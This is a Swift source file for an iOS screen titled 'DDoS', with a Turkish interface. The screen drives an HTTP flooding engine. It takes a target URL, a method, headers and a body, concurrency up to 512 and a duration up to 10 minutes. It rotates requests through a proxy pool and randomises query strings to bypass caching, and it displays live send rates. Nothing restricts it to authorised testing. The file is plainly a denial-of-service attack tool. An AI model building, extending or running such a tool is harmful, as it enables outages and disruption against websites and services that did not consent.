// Sources/Proxy/ProxDDoSView.swift
import SwiftUI

struct ProxDDoSView: View {
    @StateObject private var store = ProxyStore()
    @StateObject private var engine = DDoSEngine()

    @State private var target = "https://"
    @State private var method = "GET"
    @State private var headersText = "Accept: */*\nUser-Agent: auto"
    @State private var bodyText = ""
    @State private var concurrency: Double = 32
    @State private var duration: Double = 60
    @State private var randomizePath = true
    @State private var showProxy = false
    @State private var showLogs = false
    @State private var err: String?

    private let methods = ["GET", "POST", "PUT", "DELETE", "HEAD", "PATCH", "OPTIONS"]

    var body: some View {
        NavigationStack {
            Form {
                targetSection
                headerSection
                paramsSection
                proxySection
                liveSection
                if showLogs { logSection }
                actionSection
            }
            .navigationTitle("DDoS")
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button {
                        showLogs.toggle()
                        engine.setPublishLogs(showLogs)
                    } label: {
                        Image(systemName: showLogs
                              ? "list.bullet.rectangle.fill"
                              : "list.bullet.rectangle")
                    }
                }
            }
            .sheet(isPresented: $showProxy) { ProxyEditorView(store: store) }
            .alert("Hata", isPresented: Binding(get: { err != nil },
                                                set: { if !$0 { err = nil } })) {
                Button("Tamam", role: .cancel) {}
            } message: { Text(err ?? "") }
            .onAppear {
                engine.attach(store: store)
                engine.setPublishLogs(showLogs)
            }
            .onDisappear { engine.setPublishLogs(false) }
        }
    }

    @ViewBuilder private var targetSection: some View {
        Section("Hedef") {
            TextField("https://ornek.com veya http://IP:port", text: $target)
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
                .keyboardType(.URL)
            Picker("Method", selection: $method) {
                ForEach(methods, id: \.self) { Text($0) }
            }
        }
    }

    @ViewBuilder private var headerSection: some View {
        Section("Header / Body") {
            TextEditor(text: $headersText)
                .frame(minHeight: 80)
                .font(.system(.footnote, design: .monospaced))
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
            TextEditor(text: $bodyText)
                .frame(minHeight: 60)
                .font(.system(.footnote, design: .monospaced))
                .textInputAutocapitalization(.never)
                .autocorrectionDisabled()
            Text("Body yalnızca GET/HEAD dışı methodlarda gönderilir.")
                .font(.caption2).foregroundStyle(.secondary)
        }
    }

    @ViewBuilder private var paramsSection: some View {
        Section("Parametreler") {
            HStack { Text("Eşzamanlılık"); Spacer(); Text("\(Int(concurrency))").monospacedDigit() }
            Slider(value: $concurrency, in: 1...512, step: 1)
            HStack { Text("Süre"); Spacer(); Text("\(Int(duration)) sn").monospacedDigit() }
            Slider(value: $duration, in: 5...600, step: 5)
            Toggle("Cache bypass (rastgele query)", isOn: $randomizePath)
        }
    }

    @ViewBuilder private var proxySection: some View {
        Section {
            Button { showProxy = true } label: {
                HStack {
                    Text("Proxy Havuzu")
                    Spacer()
                    Text(subtitle).foregroundStyle(.secondary)
                }
            }
        }
    }

    private var subtitle: String {
        var parts: [String] = ["\(store.count) adet"]
        if store.cooldownCount > 0 { parts.append("\(store.cooldownCount) soğumada") }
        return parts.joined(separator: " · ")
    }

    @ViewBuilder private var liveSection: some View {
        Section("Canlı") {
            row("Gönderilen", "\(engine.stats.sent)")
            row("Başarılı", "\(engine.stats.success)")
            row("Başarısız", "\(engine.stats.failed)")
            row("Bayt", ByteCountFormatter.string(fromByteCount: Int64(engine.stats.bytes),
                                                  countStyle: .binary))
            row("RPS", String(format: "%.1f", engine.stats.rps))
            row("Ort. Gecikme", String(format: "%.0f ms", engine.stats.avgLatencyMs))
            if !engine.errors.isEmpty {
                let list = engine.errors
                    .map { "\($0.key.rawValue): \($0.value)" }
                    .sorted().joined(separator: "  ")
                Text(list).font(.caption2).foregroundStyle(.secondary)
            }
        }
    }

    @ViewBuilder private var logSection: some View {
        Section {
            if engine.logs.isEmpty {
                Text("Henüz kayıt yok.")
                    .font(.caption).foregroundStyle(.secondary)
            } else {
                ForEach(engine.logs.suffix(50).reversed()) { entry in
                    logRow(entry)
                }
            }
            Button(role: .destructive) {
                engine.clearLogs()
            } label: {
                Text("Logları temizle").frame(maxWidth: .infinity)
            }
        } header: {
            HStack {
                Text("Log")
                Spacer()
                Text("\(engine.logs.count)")
                    .font(.caption2).foregroundStyle(.secondary)
            }
        }
    }

    private func logRow(_ e: LogEntry) -> some View {
        HStack(alignment: .top, spacing: 8) {
            Circle()
                .fill(e.error == nil ? Color.green : Color.red)
                .frame(width: 6, height: 6)
                .padding(.top, 6)
            VStack(alignment: .leading, spacing: 2) {
                Text("\(e.method) \(e.path)")
                    .font(.system(.caption, design: .monospaced))
                    .lineLimit(1)
                Text("\(e.proxy)  ·  \(e.status)  ·  \(e.ms)ms  ·  \(e.bytes)B\(e.error.map { "  ·  \($0)" } ?? "")")
                    .font(.system(.caption2, design: .monospaced))
                    .foregroundStyle(.secondary)
                    .lineLimit(1)
            }
        }
    }

    @ViewBuilder private var actionSection: some View {
        Section {
            Button(engine.running ? "Durdur" : "Başlat") {
                engine.running ? engine.stop() : start()
            }
            .frame(maxWidth: .infinity)
            .foregroundStyle(engine.running ? .red : .green)
        }
    }

    private func row(_ k: String, _ v: String) -> some View {
        HStack { Text(k); Spacer(); Text(v).monospacedDigit() }
    }

    private func start() {
        guard let comps = URLComponents(string: target.trimmingCharacters(in: .whitespaces)),
              let scheme = comps.scheme?.lowercased(),
              scheme == "http" || scheme == "https",
              let host = comps.host, !host.isEmpty,
              let url = comps.url else {
            err = "Geçerli bir http/https URL gir."
            return
        }
        engine.start(url: url, method: method,
                     headers: parseHeaders(headersText),
                     body: bodyText.isEmpty ? nil : bodyText.data(using: .utf8),
                     concurrency: Int(concurrency), duration: duration,
                     randomizePath: randomizePath)
    }

    private func parseHeaders(_ text: String) -> [String: String] {
        var out: [String: String] = [:]
        for line in text.split(whereSeparator: { $0 == "\n" || $0 == "\r" }) {
            guard let c = line.firstIndex(of: ":") else { continue }
            let k = line[line.startIndex..<c].trimmingCharacters(in: .whitespaces)
            let v = line[line.index(after: c)...].trimmingCharacters(in: .whitespaces)
            if k.isEmpty { continue }
            if v.lowercased() == "auto" { continue }
            out[k] = v
        }
        return out
    }
}

struct ProxyEditorView: View {
    @ObservedObject var store: ProxyStore
    @Environment(\.dismiss) private var dismiss
    @State private var text = ""

    var body: some View {
        NavigationStack {
            VStack(spacing: 0) {
                TextEditor(text: $text)
                    .font(.system(.footnote, design: .monospaced))
                    .textInputAutocapitalization(.never)
                    .autocorrectionDisabled()
                    .padding(8)
                Divider()
                HStack {
                    Text("\(store.count) geçerli")
                        .font(.caption).foregroundStyle(.secondary)
                    Spacer()
                    Button("Temizle") { text = ""; store.clear() }
                        .foregroundStyle(.red)
                    Button("Kaydet") {
                        store.rawText = text
                        store.save()
                        dismiss()
                    }.buttonStyle(.borderedProminent)
                }
                .padding()
            }
            .navigationTitle("Proxy Listesi")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .cancellationAction) {
                    Button("Kapat") { dismiss() }
                }
            }
            .onAppear { text = store.rawText }
        }
    }
}
